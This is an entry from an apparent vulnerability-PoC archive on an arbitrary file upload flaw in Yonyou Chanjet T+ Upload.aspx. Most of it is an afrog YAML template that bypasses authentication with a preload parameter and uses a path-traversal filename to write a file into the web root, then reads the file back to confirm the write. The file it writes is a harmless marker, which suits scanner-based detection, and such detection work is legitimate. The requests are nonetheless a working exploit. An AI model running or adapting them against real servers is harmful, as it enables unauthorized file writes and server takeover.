---
title: 'yonyou-chanjet-tplus-file-upload: 用友 畅捷通T+ Upload.aspx 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 畅捷通T Plus
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-chanjet-tplus-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/MFvisaTFY1O1HWZWSUuwR0vCugH6uiWZxESRxsqGjIGNmkbAnLykgfTEq5gydg9SiNBzLnZzowx1yWnuwpTHqV4uVr777TKfbCwYGBAynDUv2g8-lovjFqmnrysuOrSDVgDjJfkxoYJpvqtDNEFPd5c
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%94%A8%E5%8F%8B-%E7%95%85%E6%8D%B7%E9%80%9AT+-Upload.aspx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17684758.html
- https://zhuanlan.zhihu.com/p/622179945
- https://blog.nsfocus.net/t/
- https://stack.chaitin.com/vuldb/detail/157cc620-700c-47f7-9aa8-c3590a6cca04
- https://whoopscs.com/posts/cnvd-2022-60632/
- https://it.ruc.edu.cn/wlaq/b9e593cfb51742c9a55d1f7210815e9a.htm
- https://www.secrss.com/articles/46391
- https://www.h3c.com/cn/d_202211/1715110_30003_0.htm
- https://github.com/izj007/wechat/blob/main/articles/%5BZ2O%E5%AE%89%E5%85%A8%E6%94%BB%E9%98%B2%5D-2022-9-23-CNVD-2022-60632%20%E7%95%85%E6%8D%B7%E9%80%9A%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.md
- https://qkl.seebug.org/vuldb/ssvid-99565
- https://www.cnblogs.com/bmjoker/p/16794685.html
- http://www.qdtill.cn/m/news.asp?id=6611
---

# yonyou-chanjet-tplus-file-upload: 用友 畅捷通T+ Upload.aspx 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MFvisaTFY1O1HWZWSUuwR0vCugH6uiWZxESRxsqGjIGNmkbAnLykgfTEq5gydg9SiNBzLnZzowx1yWnuwpTHqV4uVr777TKfbCwYGBAynDUv2g8-lovjFqmnrysuOrSDVgDjJfkxoYJpvqtDNEFPd5c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：畅捷通T Plus
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 畅捷通T+ Upload.aspx接口存在任意文件上传漏洞，攻击者通过 preload 参数绕过身份验证进行文件上传，控制服务器app="畅捷通-TPlus"

## PoC

```yaml
id: yonyou-chanjet-tplus-file-upload

info:
  name: 用友 畅捷通T+ Upload.aspx 任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |
    用友 畅捷通T+ Upload.aspx接口存在任意文件上传漏洞，攻击者通过 preload 参数绕过身份验证进行文件上传，控制服务器
    app="畅捷通-TPlus"
  reference:
    - http://wiki.peiqi.tech/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9AT+%20Upload.aspx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html

set:
  r1: randomLowercase(8)
  md5str: md5(r1)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /tplus/SM/SetupAccount/Upload.aspx?preload=1
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"File1\"; filename=\"../../../../../../../Program Files (x86)/Chanjet/TPlusStd/WebSite/{{r1}}.txt\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        {{md5str}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /tplus/{{r1}}.txt?preload=1
    expression: response.body.bcontains(bytes(md5str))
  r2:
    request:
      method: POST
      path: /tplus/SM/SetupAccount/Upload.aspx?preload=1
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"File1\"; filename=\"{{r1}}.txt\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        {{md5str}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200
  r3:
    request:
      method: GET
      path: /tplus/SM/SetupAccount/images/{{r1}}.txt?preload=1
    expression: response.body.bcontains(bytes(md5str))
  
expression: (r0() && r1()) || (r2() && r3())
```

独立文件：[`pocs/2025/2025_yonyou-chanjet-tplus-file-upload-用友-畅捷通t-upload-aspx-任意文件上传漏洞.yaml`](../../pocs/2025/2025_yonyou-chanjet-tplus-file-upload-用友-畅捷通t-upload-aspx-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-chanjet-tplus-file-upload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%94%A8%E5%8F%8B-%E7%95%85%E6%8D%B7%E9%80%9AT+-Upload.aspx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17684758.html
- https://zhuanlan.zhihu.com/p/622179945
- https://blog.nsfocus.net/t/
- https://stack.chaitin.com/vuldb/detail/157cc620-700c-47f7-9aa8-c3590a6cca04
- https://whoopscs.com/posts/cnvd-2022-60632/
- https://it.ruc.edu.cn/wlaq/b9e593cfb51742c9a55d1f7210815e9a.htm
- https://www.secrss.com/articles/46391
- https://www.h3c.com/cn/d_202211/1715110_30003_0.htm
- https://github.com/izj007/wechat/blob/main/articles/%5BZ2O%E5%AE%89%E5%85%A8%E6%94%BB%E9%98%B2%5D-2022-9-23-CNVD-2022-60632%20%E7%95%85%E6%8D%B7%E9%80%9A%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.md
- https://qkl.seebug.org/vuldb/ssvid-99565
- https://www.cnblogs.com/bmjoker/p/16794685.html
- http://www.qdtill.cn/m/news.asp?id=6611
